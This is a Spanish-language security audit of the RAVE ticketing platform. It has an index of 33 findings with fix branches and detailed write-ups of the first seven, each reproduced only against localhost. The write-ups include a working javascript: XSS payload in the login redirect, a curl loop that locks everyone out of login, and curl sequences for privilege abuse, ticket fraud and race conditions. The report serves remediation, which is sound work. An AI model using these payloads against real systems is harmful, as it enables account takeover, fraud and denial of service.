# 01 — Vulnerabilidades de RAVE (Fase 1: auditoría inicial)Corregido (pendiente re-verificación) — `fix/v01-redirect-login` @ `60f1012` |Corregido (pendiente re-verificación) — `fix/v03-ip-real-rate-limit` @ `3a51187` |Corregido (pendiente re-verificación) — `fix/v05-gestion-admins-solo-super` @ `8ebe3c8` |Requiere aprobación del diff (toca auth) — `fix/v06-revocar-sesiones` @ `6644835` |Corregido (pendiente re-verificación) — `fix/v07-carrera-estado-boleto` @ `a1aeeea` |

## 1. Resumen

| Campo | Valor |
|---|---|
| Fecha | 2026-12-09 |
| Rama / commit | `develop` @ `ef92343` |
| Pruebas dinámicas | **Sí**, solo contra el stack local: `localhost:3001` (backend), `localhost:3000` (frontend) y `localhost:9000` (MinIO); la BD se consultó con `docker compose exec db psql`. La XSS del login se reprodujo con Edge headless (CDP) contra `localhost:3000`. No se tocó PRE, PRO, la VM ni ningún dominio externo. La única salida a la red fue `npm audit`, que forma parte del método. |
| Credenciales | Usuarios del seed (`admin@rave.local`, `superadmin@rave.local`) con la contraseña de desarrollo de `apps/backend/prisma/seed.ts:6`. |
| Hallazgos | **Crítica 0 · Alta 4 · Media 6 · Baja 8**. Total: 18. |

Lo más serio:
- El parámetro `redirect` del login permite **XSS** con un clic.
- **Un boleto entra a cualquier evento**, aunque esté cerrado.
- Detrás del BFF, el rate limiting **trata a todos los usuarios como una sola IP**: cualquiera, sin cuenta, puede bloquear el login de toda la plataforma.
- La versión de **Next.js** tiene advertencias críticas sin parchear.

La validación criptográfica del QR y el CAS contra la doble entrada están bien hechos (ver §4).

### Preparación común para las PoC

```bash
B=http://localhost:3001
PW='<contraseña de desarrollo de apps/backend/prisma/seed.ts:6>'
# X-Forwarded-For solo sirve para no agotar el límite de login de la IP del host; funciona porque en
# local el backend se publica en el puerto 3001 (en PRE/PRO no tiene "ports").
login(){ curl -s -X POST $B/auth/login -H 'Content-Type: application/json' -H "X-Forwarded-For: $3" \
  -d "{\"email\":\"$1\",\"password\":\"$2\"}" | node -pe "JSON.parse(require('fs').readFileSync(0)).accessToken"; }
A=$(login admin@rave.local "$PW" 10.0.0.1)          # admin
S=$(login superadmin@rave.local "$PW" 10.0.0.2)     # super_admin
curl -s -X POST $B/usuarios/escaneadores -H "Authorization: Bearer $A" -H 'Content-Type: application/json' \
  -d '{"nombre":"Esc PoC","email":"poc-esc@rave.local","password":"PocPass123!"}'
E=$(login poc-esc@rave.local 'PocPass123!' 10.0.0.3)  # escaneador
```

**Cómo se obtiene el token del QR:**
1. Descargar el PDF con `GET /boletos/:id/pdf`.
2. Extraer la imagen RGB del QR (XObject con FlateDecode).
3. Decodificarla con el zxing que ya trae `apps/frontend/node_modules/html5-qrcode/third_party/zxing-js.umd.js` (script en el Apéndice A).
4. Comprobar que `sha256(token)` coincide con el `tokenValidacionHash` de la BD.

---

## 2. Índice

| ID | Severidad | Título | Estado |
|---|---|---|---|
| V-01 | Alta | XSS y open redirect en `/login?redirect=` (`javascript:`) | **Cerrado** (re-verificado) — `fix/v01-redirect-login` |
| V-02 | Alta | El escaneo no comprueba el evento: un boleto entra a cualquier evento, incluso cerrado | **Cerrado** (re-verificado, diff aprobado) — `fix/v02-escaneo-por-evento` |
| V-03 | Alta | Rate limiting con la IP del BFF: DoS del login sin autenticar y límite global compartido | **Cerrado** (re-verificado) — `fix/v03-ip-real-rate-limit` |
| V-04 | Alta | Next.js 14.2.35 con advertencias críticas y altas alcanzables sin autenticación | **Cerrado** (re-verificado) — `fix/v04-actualizar-next` |
| V-05 | Media | Un admin crea administradores y edita al super_admin (lo deja sin poder entrar) | **Cerrado** (re-verificado) — `fix/v05-gestion-admins-solo-super` |
| V-06 | Media | Sesiones no revocables: cambiar la contraseña o hacer logout no invalida tokens, y el refresh no rota | **Cerrado** (re-verificado, diff aprobado) — `fix/v06-revocar-sesiones` |
| V-07 | Media | Carrera escaneo vs cancelar/reembolsar/bloquear: la cancelación se deshace o el ingreso se borra | **Cerrado** (re-verificado, ver V-19) — `fix/v07-carrera-estado-boleto` |
| V-08 | Media | Carrera en el folio: ventas simultáneas dejan ventas huérfanas sin boleto que sí cuentan como ingresos | **Cerrado con observaciones** (re-verificado, diff aprobado; ver V-22) — `fix/v08-folio-atomico` @ `48ed4be` |
| V-09 | Media | El clonado PRO→PRE copia los PDF con tokens válidos de PRO y datos personales sin anonimizar | **Cerrado** (re-verificado) — `fix/v09-pre-sin-boletos-pro` @ `6a06595` |
| V-10 | Media | `montoTotal` y `cantidadPersonas` los fija el cliente; `precioBase` se ignora | **Cerrado con observaciones** (re-verificado, diff aprobado; ver V-27, V-28) — `fix/v10-precio-servidor` @ `10b1f73` |
| V-11 | Baja | Enumeración de usuarios por tiempo de respuesta en `/auth/login` | **Cerrado** (re-verificado, diff aprobado) — `fix/v11-login-tiempo-constante` @ `aad6df4` |
| V-12 | Baja | `logoUrl` / `imagenFondoUrl` son claves libres del bucket: se lee cualquier objeto, incluidos los PDF de boletos | **Cerrado** (re-verificado) — `fix/v12-claves-imagen-evento` @ `ea03797` |
| V-13 | Baja | El proxy BFF no valida el Origin y acepta `x-www-form-urlencoded` (CSRF desde el mismo sitio) | **Cerrado con observaciones** (re-verificado) — `fix/v13-proxy-origin` @ `8ac8f2b` |
| V-14 | Baja | El frontend no envía cabeceras de seguridad (CSP, frame-ancestors, HSTS…) | **Cerrado con observaciones** (re-verificado) — `fix/v14-cabeceras-frontend` @ `6be0697` |
| V-15 | Baja | Inyección de fórmulas en la exportación CSV/Excel | **Cerrado** (re-verificado) — `fix/v15-formulas-reportes` @ `64e3a82` |
| V-16 | Baja | Pass-back: la salida libera cupo y permite reingresar sin control | **Cerrado con observaciones** (re-verificado, diff aprobado; ver V-27) — `fix/v16-control-reingreso` @ `2dc59f0` |
| V-17 | Baja | Bitácora incompleta: no registra logins fallidos, guarda IP nula en cancelar/reembolsar y la IP de lo demás es la del BFF | **Cerrado** (re-verificado) — `fix/v17-bitacora-completa` @ `59b1a0a` |
| V-18 | Baja | Errores de dominio y entradas fuera de rango devuelven 500 en vez de 4xx | **Cerrado con observaciones** (re-verificado) — `fix/v18-errores-4xx` @ `5119df3` |
| V-19 | Baja | (nuevo, por V-07) Si un escaneo pierde la carrera contra una cancelación, se reporta `YaUtilizado`/`SinIngresos` en vez de `Fraude` | **Cerrado** (re-verificado) — `fix/v19-mensaje-escaneo-terminal` @ `727fb3c` |
| V-20 | Baja | (nuevo, por V-02) `GET`/`PUT /eventos/:id/escaneadores` responden 500 con un id que no es UUID (falta `ParseUUIDPipe`) | **Cerrado con observaciones** (re-verificado) — `fix/v18-errores-4xx` @ `5119df3` |
| V-21 | Baja | (integración V-03 + V-06) El logout del BFF no reenvía la IP del cliente al backend | **Cerrado** — `fix/v21-logout-ip` @ `6eb59c4` |
| V-22 | Media | (ya existía; lo hace evidente V-08) Si falla la generación o la subida del PDF, el boleto queda válido pero sin PDF y su token se pierde para siempre | **Cerrado con observaciones** (re-verificado; ver V-26) — `fix/v22-regenerar-pdf` @ `08c5435` |
| V-23 | Baja | (ya existía) Un email duplicado al editar o crear usuarios en paralelo devuelve 500 en vez de 409 | **Cerrado** (re-verificado) — `fix/v23-email-duplicado-409` @ `67f9944` |
| V-24 | Baja | (ya existía) `bloquearPorFraude` sobrescribe estados terminales (Cancelado o Reembolsado → BloqueadoPorFraude) | **Cerrado** (re-verificado) — `fix/v24-bloqueo-sobre-terminal` @ `f89ac95` |
| V-25 | Baja | (residual de V-14) Las rutas `/api/*` del BFF, incluidas las que sirven logos y PDF, no llevan nosniff ni XFO | **Cerrado** (re-verificado) — `fix/v25-cabeceras-api` @ `fd6ad42` |
| V-26 | Baja | (nuevo, por V-22) Varias regeneraciones de PDF a la vez pueden dejar un PDF cuyo QR no vale | **Cerrado** (re-verificado) — `fix/v26-regenerar-pdf-concurrente` @ `3bda11b` |
| V-27 | Baja | (nuevo, por V-10 y V-16) Los booleanos de los DTO aceptan texto y lo convierten a true (`esCortesia: "false"` emite cortesía, `permiteReingreso: "false"` lo deja activo) | **Cerrado** (re-verificado, diff aprobado) — `fix/v27-booleanos-estrictos` @ `b9e626d` |
| V-28 | Baja | (residual de V-10) Cambiar `precioBase` no deja el valor anterior ni el nuevo en la bitácora; editar el precio, vender y revertirlo pasa casi inadvertido | **Cerrado** (re-verificado) — `fix/v28-bitacora-cambio-precio` @ `29ddd1d` |
| V-29 | Baja | (residual de V-17) Las acciones nuevas `VENTA_CORTESIA`, `VENTA_MONTO_CERO` y `BOLETO_PDF_*` se registran con `ipAddress: null`; `POST /ventas` devuelve `tokenValidacionHash` | **Cerrado** (re-verificado) — `fix/v29-bitacora-ip-y-respuesta-venta` @ `b9e5b46` |
| V-30 | Baja | (ya existía) El email distingue mayúsculas: `A@x` y `a@x` pueden ser cuentas distintas | **Cerrado** (re-verificado) — `fix/v30-email-normalizado` @ `f11ceca` |
| V-31 | Media | (regresión de la primera corrección de V-30, nunca integrada) `findByEmail` con `mode: 'insensitive'` se traduce a `ILIKE` sin escapar `%` ni `_`: `%@rave.local` con la contraseña del admin entra como el admin | **Cerrado** (nunca llegó a `develop`; la corrección rehecha de V-30 usa búsqueda exacta) |
| V-32 | Baja | El dominio del email acepta Unicode (`admin@rаve.local` con "а" cirílica): se pueden crear cuentas que se ven iguales en la UI. Solo pueden hacerlo admin y super_admin | **Cerrado** (re-verificado) — `fix/v32-v33-email-dominio-fecha` @ `3963b3d` |
| V-33 | Baja | `fecha` del evento acepta números y booleanos (`0`, `false` → 1970-01-01), misma familia que V-27. Solo puede hacerlo un admin | **Cerrado** (re-verificado) — `14e3882`, `481ce0e`, `fix/v33b-rango-fecha` @ `fc0647a` |

---

## 3. Hallazgos

### V-01 — XSS y open redirect en `/login?redirect=`

| Campo | Valor |
|---|---|
| **ID** | V-01 |
| **Severidad** | **Alta**. Ejecuta JS arbitrario en el origen de la app con la sesión del admin o super_admin (impacto alto). Basta con que la víctima abra un enlace del dominio legítimo e inicie sesión (facilidad media). |
| **Archivo:línea** | `apps/frontend/src/components/auth/LoginForm.tsx:36-37`; `apps/frontend/src/middleware.ts:31` (rellena `redirect`); comportamiento de Next en `apps/frontend/node_modules/next/dist/client/components/app-router.js:95-97` (`isExternalURL`) y `:396-402` (`location.assign`) |
| **Descripción** | Tras un login correcto, `router.push(redirect)` recibe el valor crudo de `searchParams.get('redirect')`. En Next 14.2.35, cuando la URL no es del mismo origen, `router.push` hace `window.location.assign(url)`. Con `https://…` eso es un open redirect; con `javascript:…`, ejecuta código en el contexto de `localhost:3000`, porque no hay CSP (V-14). Las cookies `rave_at`/`rave_rt` son httpOnly, pero da igual: el JS inyectado llama a `/api/proxy/*` y el BFF le añade el Bearer. |
| **Prueba de concepto LOCAL** | Dinámica, con Edge headless contra `localhost:3000`. Resultado: `document.title = "XSS-OK origin=http://localhost:3000 admins_leidos=3"`; el payload leyó `/usuarios/administradores` con la sesión de la víctima. |
| **Impacto** | Toma de cuenta funcional. Con un admin como víctima: crear admins o escaneadores, cancelar boletos, emitir ventas y descargar todos los PDF con sus tokens. Con un super_admin: control total, incluidos los cambios de rol. |
| **Recomendación** | Aceptar solo rutas internas: `const seguro = redirect && /^\/(?!\/|\\)/.test(redirect) ? redirect : destinoDefecto;`. Validar lo mismo en el middleware y añadir CSP (V-14). |
| **Estado** | **Cerrado** (re-verificado por el auditor) |
| **Rama/commit del fix** | `fix/v01-redirect-login` @ `60f1012` |

```text
# 1) Con la sesión cerrada (o el access token caducado), abrir:
http://localhost:3000/login?redirect=javascript:fetch('/api/proxy/usuarios/administradores').then(r=>r.json()).then(j=>{document.title='XSS-OK origin='+location.origin+' admins_leidos='+j.length})
# 2) Iniciar sesión como admin@rave.local -> el título pasa a "XSS-OK origin=http://localhost:3000 admins_leidos=3"
# Open redirect (mismo camino): http://localhost:3000/login?redirect=https://example.invalid
```
Reproducción automatizada: se lanzó `msedge --headless=new --remote-debugging-port=9333 --user-data-dir=<tmp>`. Un script de Node, por CDP, navega a la URL, rellena el formulario (setter nativo + evento `input`), hace clic en enviar y lee `document.title`.

---

### V-02 — El escaneo no comprueba el evento

| Campo | Valor |
|---|---|
| **ID** | V-02 |
| **Severidad** | **Alta**. Fraude de acceso directo en la puerta (impacto alto). Lo puede hacer cualquier asistente que tenga un boleto con cupo, de cualquier evento, sin conocimientos técnicos (facilidad alta). |
| **Archivo:línea** | `apps/backend/src/application/dtos/escaneos.dto.ts:4-16` (no hay `eventoId`); `apps/backend/src/application/use-cases/escaneos/validar-entrada.use-case.ts:44-97` (no compara el evento ni su estado) y `:86-95` (la respuesta no dice el evento); `apps/frontend/src/components/scanner/ScannerView.tsx:80` (el escáner no elige evento) |
| **Descripción** | `POST /escaneos/validar` solo recibe `{uuid, token, personasIngresan}`, y el caso de uso nunca consulta `boleto.eventoId` ni si el evento está `activo`. Consecuencias: un boleto del evento A sirve en la puerta del evento B, y un boleto de un evento **cerrado** sigue siendo válido. La respuesta muestra folio y comprador pero no el evento, así que el escaneador no tiene cómo notarlo. |
| **Prueba de concepto LOCAL** | Pasos: crear el evento A, vender un boleto de 5 personas, registrar la entrada de 2, **cerrar** el evento y volver a escanear. Resultado: `{"resultado":"Valido","mensaje":"ENTRADA VALIDA",…"personasIngresadas":3}`. Una venta nueva en el evento cerrado sí se rechaza, así que el cierre solo bloquea ventas. |
| **Impacto** | Entrada gratis o barata a eventos caros (comprar el barato y entrar al caro), reutilización del cupo sobrante de eventos pasados y pérdida directa de ingresos. |
| **Recomendación** | Añadir `eventoId` (`@IsUUID`) al DTO, tomado del evento que el escaneador tiene seleccionado o asignado. Rechazar con un resultado nuevo (`OtroEvento`) si `boleto.eventoId !== dto.eventoId`, y con `Fraude`/`EventoCerrado` si el evento no está activo. Incluir el nombre del evento en la respuesta. |
| **Estado** | Requiere aprobación del diff. El usuario eligió asignar escaneadores a eventos.<br>• **Esquema:** tabla nueva `EventoEscaneador`, migración `20261209000000_evento_escaneador` que solo agrega (expand-only).<br>• **Endpoints nuevos:** `GET/PUT /eventos/:id/escaneadores` (admin) y `GET /escaneos/mis-eventos`.<br>• **Escaneo:** `eventoId` es obligatorio. Un escaneador no asignado recibe 403; un evento cerrado o inexistente da `EventoCerrado`, y un boleto de otro evento da `OtroEvento`.<br>• **UI:** selector de evento en `/escanear` y modal de asignación en Eventos.<br>• **Verificado:** 12 tests nuevos, migración aplicada en una BD efímera sin diferencias contra el esquema, y prueba de punta a punta con el PoC original, que ahora da `EventoCerrado`.<br>• **Operación:** tras el despliegue, los escaneadores no escanean hasta que un admin los asigna. |
| **Rama/commit del fix** | `fix/v02-escaneo-por-evento` @ `966bc63` (esquema y migración), `0bb2fd6` (backend y tests), `ce497d6` (frontend) |

```bash
EVA=$(curl -s -X POST $B/eventos -H "Authorization: Bearer $A" -H 'Content-Type: application/json' \
  -d '{"nombre":"Evento PoC","fecha":"2027-01-15T22:00:00Z","precioBase":500}' | node -pe "JSON.parse(require('fs').readFileSync(0)).id")
BID=$(curl -s -X POST $B/ventas -H "Authorization: Bearer $A" -H 'Content-Type: application/json' \
  -d "{\"eventoId\":\"$EVA\",\"nombreComprador\":\"Comprador PoC\",\"cantidadPersonas\":5}" | node -pe "JSON.parse(require('fs').readFileSync(0)).boleto.id")
curl -s $B/boletos/$BID/pdf -H "Authorization: Bearer $A" -o b.pdf
QR=$(node qr.js b.pdf); UUID=$(node -pe "JSON.parse(process.argv[1]).uuid" "$QR"); TOK=$(node -pe "JSON.parse(process.argv[1]).token" "$QR")
curl -s -X PATCH $B/eventos/$EVA/cerrar -H "Authorization: Bearer $A" >/dev/null
curl -s -X POST $B/escaneos/validar -H "Authorization: Bearer $E" -H 'Content-Type: application/json' \
  -d "{\"uuid\":\"$UUID\",\"token\":\"$TOK\",\"personasIngresan\":1}"
# -> {"resultado":"Valido","mensaje":"ENTRADA VALIDA",...}
```

---

### V-03 — Rate limiting con la IP del BFF

| Campo | Valor |
|---|---|
| **ID** | V-03 |
| **Severidad** | **Alta**. Cualquiera, sin autenticarse, lo explota con 10 peticiones por minuto (facilidad muy alta). Bloquea el login de **todos** los usuarios, y el límite global de 100 por minuto se reparte entre toda la operación del día del evento (impacto alto en disponibilidad). |
| **Archivo:línea** | `apps/backend/src/main.ts:17` (`trust proxy` 1); `apps/backend/src/app.module.ts:24-32,46` (`ThrottlerGuard` global, 100 por 60 s, clave `req.ip`); `apps/backend/src/presentation/controllers/auth.controller.ts:31` (login 10 por 60 s); `apps/frontend/src/app/api/proxy/[...path]/route.ts:18-26` y `apps/frontend/src/lib/backend-auth.ts:15-20` (no reenvían la IP del cliente) |
| **Descripción** | El navegador nunca habla con el backend: todo pasa por Next (`fetch` server-side), que no reenvía `X-Forwarded-For` ni `CF-Connecting-IP`. Para el backend, todas las peticiones vienen de la IP del contenedor del frontend. Así, el throttler cuenta a toda la plataforma como **un solo cliente**: 10 logins por minuto y 100 peticiones por minuto en total, sumando escaneadores, dashboard y admins. |
| **Prueba de concepto LOCAL** | Se hicieron 10 logins fallidos por `localhost:3000`, cada uno con un `X-Forwarded-For` distinto, y después el login **correcto** del admin desde otra "IP". Resultado: `401 ×10, 429`; el admin legítimo recibe `{"message":"ThrottlerException: Too Many Requests"} [429]`. En la bitácora, el último `LOGIN` vía frontend tiene `ipAddress = ::ffff:172.18.0.5`, la IP del contenedor `infra-frontend-1`. Nota: en local, pegando directo a `:3001`, el XFF del cliente sí se respeta y permite saltarse el límite (12 intentos con IPs distintas, ningún 429). En PRE/PRO eso no aplica porque el backend no publica puertos (`infra/docker-compose.stack.yml:59`). |
| **Impacto** | DoS sin autenticar del login, sostenible con 10 peticiones por minuto. El día del evento, con varios escaneadores y el dashboard abiertos, se superan las 100 peticiones por minuto y los escaneos legítimos reciben 429 en la puerta. Además, la protección contra fuerza bruta por IP no existe en la práctica. |
| **Recomendación** | (1) En el proxy y en `backend-auth.ts`, reenviar la IP real: `X-Forwarded-For` con el valor de `cf-connecting-ip` (o el XFF que añade Caddy), y ajustar `trust proxy` al número real de saltos o usar un `getTracker` propio que lea esa cabecera solo si la petición viene de la red interna. (2) En rutas autenticadas, usar `req.user.sub` como clave del throttler en lugar de la IP, y subir el límite de `/escaneos/*`. (3) En el login, limitar también por email, no solo por IP. |
| **Estado** | **Cerrado** (re-verificado por el auditor) |
| **Rama/commit del fix** | `fix/v03-ip-real-rate-limit` @ `3a51187` |

```bash
for i in $(seq 1 11); do curl -s -o /dev/null -w "%{http_code} " -X POST localhost:3000/api/auth/login \
  -H 'Content-Type: application/json' -H "X-Forwarded-For: 203.0.113.$i" -d '{"email":"noexiste@poc.local","password":"x"}'; done; echo
curl -s -X POST localhost:3000/api/auth/login -H 'Content-Type: application/json' -H 'X-Forwarded-For: 198.51.100.7' \
  -d "{\"email\":\"admin@rave.local\",\"password\":\"$PW\"}"     # -> 429
docker compose -f infra/docker-compose.yml exec -T db psql -U rave -d ravedb -c \
  "select \"ipAddress\" from \"BitacoraAuditoria\" where accion='LOGIN' order by \"fechaHora\" desc limit 1"   # -> ::ffff:172.18.0.5
```

---

### V-04 — Next.js 14.2.35 con advertencias críticas y altas

| Campo | Valor |
|---|---|
| **ID** | V-04 |
| **Severidad** | **Alta**. Hay advertencias críticas (RCE en el Image Optimizer) y altas (DoS de RSC y Server Components) sobre superficies que se alcanzan sin autenticación. La explotabilidad exacta de los RCE depende de condiciones (SVG/AVIF) que no se pudieron confirmar. |
| **Archivo:línea** | `apps/frontend/package.json:12` (`"next": "^14.2.15"`, instalada la 14.2.35); `apps/frontend/next.config.mjs:1-6` (el optimizador de imágenes está activo por defecto); `apps/frontend/src/middleware.ts:62` (excluye `_next/image`) |
| **Descripción** | `npm audit --omit=dev` en el frontend: 1 crítica y 3 altas. Advertencias de `next` aplicables a este despliegue (self-hosted, App Router, BFF que reenvía respuestas):<br>• GHSA-2464-fhr4-w9xw y GHSA-2xp9-vwfh-vxw4: RCE en Image Optimization con SVG/AVIF.<br>• GHSA-q4gf-8mx6-v5v3 y GHSA-8h8q-6873-q5fj: DoS en Server Components.<br>• GHSA-h25m-26qc-wcjf: DoS por deserialización de RSC.<br>• GHSA-pc58-hwjq-p385: inyección de respuestas entre clientes cuando la app reenvía respuestas obtenidas con `fetch`, que es justo el patrón de `/api/proxy`.<br>• GHSA-h64f-5h5j-jqjh: DoS del Image Optimizer.<br>No aplican la de Pages Router con i18n ni las de Server Actions (no hay `"use server"`). La rama 14.x ya no recibe parches para estas advertencias. |
| **Prueba de concepto LOCAL** | Se comprobó que la superficie es alcanzable: `curl "localhost:3000/_next/image?url=%2Fbranding%2FCueva.jpg&w=64&q=75"` responde `200 image/jpeg` sin sesión. No se ejecutaron exploits de RCE ni DoS (regla de no destrucción). |
| **Impacto** | Desde la caída del frontend, que es también el único camino al backend, hasta la ejecución de código en el contenedor del frontend si se cumplen las condiciones de la advertencia. |
| **Recomendación** | Actualizar `next` a una versión fuera del rango de todas las advertencias (`npm audit` propone 16.5.1; como mínimo, la última de 15.5.x que las cierre). Mientras tanto, como el frontend no usa `next/image`, desactivar el optimizador con `images: { unoptimized: true }`. Añadir `npm audit --audit-level=high` a CI. |
| **Estado** | **Cerrado** (re-verificado por el auditor). Cambios: next 15.5.29, React 19.3.1 y un override de `postcss` a 8.5.x (el postcss 8.4.31 que fija Next 15 arrastraba avisos altos). `npm audit --omit=dev` del frontend queda en 0. Se adaptaron `cookies()` async, `params` como Promise y `outputFileTracingRoot`. Riesgo pendiente: probar en navegador `/escanear` (html5-qrcode) y `/dashboard` (recharts) con React 19. |
| **Rama/commit del fix** | `fix/v04-actualizar-next` @ `ad8dcaf`, `3daee98` (CI con `npm audit --omit=dev --audit-level=high` en el job del frontend) |

---

### V-05 — Un admin crea administradores y edita al super_admin

| Campo | Valor |
|---|---|
| **ID** | V-05 |
| **Severidad** | **Media**. Escalada horizontal y vertical parcial desde un rol que ya es privilegiado: no llega a super_admin, pero puede crear admins persistentes y bloquear al super_admin. Es trivial, pero requiere una cuenta de admin. |
| **Archivo:línea** | `apps/backend/src/presentation/controllers/administradores.controller.ts:58` (`@Roles(ADMIN)` de clase), `:77-89` (POST sin `@Roles(SUPER_ADMIN)`) y `:91-105` (PATCH `:id` sin `@Roles(SUPER_ADMIN)`; `rolesPermitidos` incluye `SUPER_ADMIN` en `:102`); `apps/backend/src/application/use-cases/usuarios/editar-usuario.use-case.ts:25,29-30`; contrato incumplido en `README.md:219` |
| **Descripción** | El README dice "`super_admin` is the only role that can manage other admins", pero el `@Roles(ADMIN)` de la clase permite a cualquier admin crear admins y editar nombre y email de cualquier admin **o super_admin**. Si cambia el email del super_admin, este ya no puede iniciar sesión. Y como `editar` no incrementa `tokenVersion`, las sesiones abiertas siguen activas sin ninguna señal de lo ocurrido. |
| **Prueba de concepto LOCAL** | Como admin:<br>• `POST /usuarios/administradores` → **201** (se creó `poc-admin2@rave.local`).<br>• `PATCH /usuarios/administradores/<id super_admin>` con `{"email":"secuestrado@poc.local"}` → **200**.<br>• Después, el login de `superadmin@rave.local` → **401 "Credenciales invalidas"** (se revirtió al terminar).<br>Controles que sí funcionan: `cambiar-rol` como admin → 403; mandar `rol`, `rolId`, `activo` o `tokenVersion` en el body → 400 por `forbidNonWhitelisted`. |
| **Impacto** | Un admin malicioso o comprometido (ver V-01) puede crear admins de respaldo y bloquear al super_admin, que es el único que podría desactivarlo. |
| **Recomendación** | Poner `@Roles(RolNombre.SUPER_ADMIN)` en `POST /` y `PATCH /:id`; el `GET` puede seguir abierto a admin si hace falta. En el caso de uso, impedir que alguien que no sea super_admin actúe sobre un `super_admin`. Ocultar `/administradores` a los admins en el middleware y en el Sidebar. |
| **Estado** | **Cerrado** (re-verificado por el auditor) |
| **Rama/commit del fix** | `fix/v05-gestion-admins-solo-super` @ `8ebe3c8` |

```bash
curl -s -X POST $B/usuarios/administradores -H "Authorization: Bearer $A" -H 'Content-Type: application/json' \
  -d '{"nombre":"Admin PoC","email":"poc-admin2@rave.local","password":"PocPass123!"}' -w " [%{http_code}]\n"   # 201
SA=$(curl -s $B/usuarios/administradores -H "Authorization: Bearer $A" | node -pe "JSON.parse(require('fs').readFileSync(0)).find(u=>u.rol==='super_admin').id")
curl -s -X PATCH $B/usuarios/administradores/$SA -H "Authorization: Bearer $A" -H 'Content-Type: application/json' \
  -d '{"email":"secuestrado@poc.local"}' -w " [%{http_code}]\n"                                                # 200
curl -s -X POST $B/auth/login -H 'Content-Type: application/json' -H 'X-Forwarded-For: 10.0.0.9' \
  -d "{\"email\":\"superadmin@rave.local\",\"password\":\"$PW\"}" -w " [%{http_code}]\n"                          # 401
curl -s -X PATCH $B/usuarios/administradores/$SA -H "Authorization: Bearer $A" -H 'Content-Type: application/json' \
  -d '{"email":"superadmin@rave.local"}' >/dev/null                                                          # revertir
```

---

### V-06 — Sesiones no revocables por el usuario

| Campo | Valor |
|---|---|
| **ID** | V-06 |
| **Severidad** | **Media**. Un token robado (por V-01, o en un dispositivo compartido de la puerta) sigue sirviendo 7 días aunque la víctima cambie la contraseña o cierre sesión. El impacto es alto, pero hace falta haber robado antes el token. |
| **Archivo:línea** | `apps/backend/src/application/use-cases/usuarios/cambiar-password-propio.use-case.ts:24-25` (no llama a `invalidarSesiones()`); `apps/backend/src/application/use-cases/auth/refresh-token.use-case.ts:12-30` (devuelve solo un access nuevo; el refresh no rota); `apps/frontend/src/app/api/auth/logout/route.ts:4-11` (solo borra cookies; el backend no tiene logout); `apps/backend/src/infrastructure/auth/jwt-token.service.ts:56-57` (refresh de 7 d) |
| **Descripción** | `tokenVersion` solo se incrementa al restablecer la contraseña, cambiar el rol o desactivar al usuario. Cuando el propio usuario cambia su contraseña o hace logout, sus access y refresh siguen siendo válidos, y el refresh se puede reutilizar sin límite hasta que caduca. |
| **Prueba de concepto LOCAL** | 1. Abrir la sesión 1 del escaneador y guardar su access y su refresh.<br>2. Desde la sesión 2, cambiar la contraseña → **204**.<br>3. Con la sesión 1: `GET /escaneos/mio` → **200** y `POST /auth/refresh` → **200**. |
| **Impacto** | La víctima no tiene forma de expulsar a un atacante: cambiar la contraseña, que es la reacción habitual ante una sospecha, no cierra nada. |
| **Recomendación** | Llamar a `usuario.invalidarSesiones()` al cambiar la contraseña y devolver tokens nuevos a la sesión actual. Crear `POST /auth/logout` en el backend que incremente `tokenVersion`, o mejor, guardar los refresh con `jti` y rotarlos en cada uso, detectando la reutilización. |
| **Estado** | Requiere aprobación del diff (toca auth) |
| **Rama/commit del fix** | `fix/v06-revocar-sesiones` @ `6644835` |

```bash
L1=$(curl -s -X POST $B/auth/login -H 'Content-Type: application/json' -H 'X-Forwarded-For: 10.9.9.1' \
  -d '{"email":"poc-esc@rave.local","password":"PocPass123!"}')
AT=$(node -pe "JSON.parse(process.argv[1]).accessToken" "$L1"); RT=$(node -pe "JSON.parse(process.argv[1]).refreshToken" "$L1")
curl -s -X PATCH $B/auth/password -H "Authorization: Bearer $E" -H 'Content-Type: application/json' \
  -d '{"passwordActual":"PocPass123!","passwordNueva":"PocPass456!"}' -w "[%{http_code}]\n"     # 204
curl -s -o /dev/null -w "%{http_code}\n" $B/escaneos/mio -H "Authorization: Bearer $AT"          # 200
curl -s -o /dev/null -w "%{http_code}\n" -X POST $B/auth/refresh -H 'Content-Type: application/json' -d "{\"refreshToken\":\"$RT\"}"  # 200
```

---

### V-07 — Carrera escaneo vs cancelar/reembolsar/bloquear

| Campo | Valor |
|---|---|
| **ID** | V-07 |
| **Severidad** | **Media**. Un boleto cancelado o bloqueado por fraude entra, y la cancelación desaparece en silencio (impacto alto en integridad). Requiere que las dos peticiones coincidan en una ventana de milisegundos: poco probable en la operación normal, pero fácil si alguien lo busca a propósito. |
| **Archivo:línea** | `apps/backend/src/infrastructure/persistence/prisma/repositories/boleto.prisma.repository.ts:60-69` (`actualizarEstado` reescribe `estado` **y** `personasIngresadas` con valores leídos antes) y `:77-78` (el CAS de ingreso no filtra por `estado`); `apps/backend/src/application/use-cases/boletos/cancelar-boleto.use-case.ts:17-24`; `reembolsar-boleto.use-case.ts:24`; `bloquear-fraude-boleto.use-case.ts:24`; `apps/backend/src/application/use-cases/escaneos/validar-entrada.use-case.ts:106` (comprueba el estado terminal sobre la copia leída) |
| **Descripción** | Las dos operaciones leen y luego escriben sin coordinarse, y hay dos formas de que choquen:<br>(a) El escaneo lee `Pendiente`, la cancelación se aplica antes de su CAS, y el CAS (`where personasIngresadas = 0`) **se aplica igual** y sobrescribe `estado = Utilizado`: la cancelación desaparece.<br>(b) La cancelación lee primero y escribe después del escaneo, y pone `personasIngresadas = 0`: el ingreso registrado se borra. |
| **Prueba de concepto LOCAL** | Se repitió 5 veces: venta de 2 personas y, en paralelo (`Promise.all`), `PATCH /boletos/:id/cancelar` + `POST /escaneos/validar`. En las 5 **ambas respuestas fueron 200** (`Cancelado` y `Valido`). Estado final: 4 de 5 en `Utilizado` con `ingresadas=2` (cancelación deshecha) y 1 de 5 en `Cancelado` con `ingresadas=0` (ingreso borrado). Script en el Apéndice B. Control: 6 escaneos concurrentes del mismo boleto dieron 1 `Valido` y 5 `YaUtilizado`, así que el CAS sí evita la doble entrada. |
| **Impacto** | Entra un boleto revocado por fraude o reembolso. El admin ve "Cancelado" (200) mientras la BD dice "Utilizado", y la auditoría no cuadra. |
| **Recomendación** | En el CAS de ingreso: `where: { id, personasIngresadas: esperado, estado: { notIn: [...ESTADOS_TERMINALES] } }`. En cancelar, reembolsar y bloquear: `updateMany({ where: { id, estado: estadoLeido, personasIngresadas: leidas }, data: { estado } })`, sin escribir `personasIngresadas`, y reintentar o responder 409 si `count === 0`. |
| **Estado** | **Cerrado** (re-verificado por el auditor) |
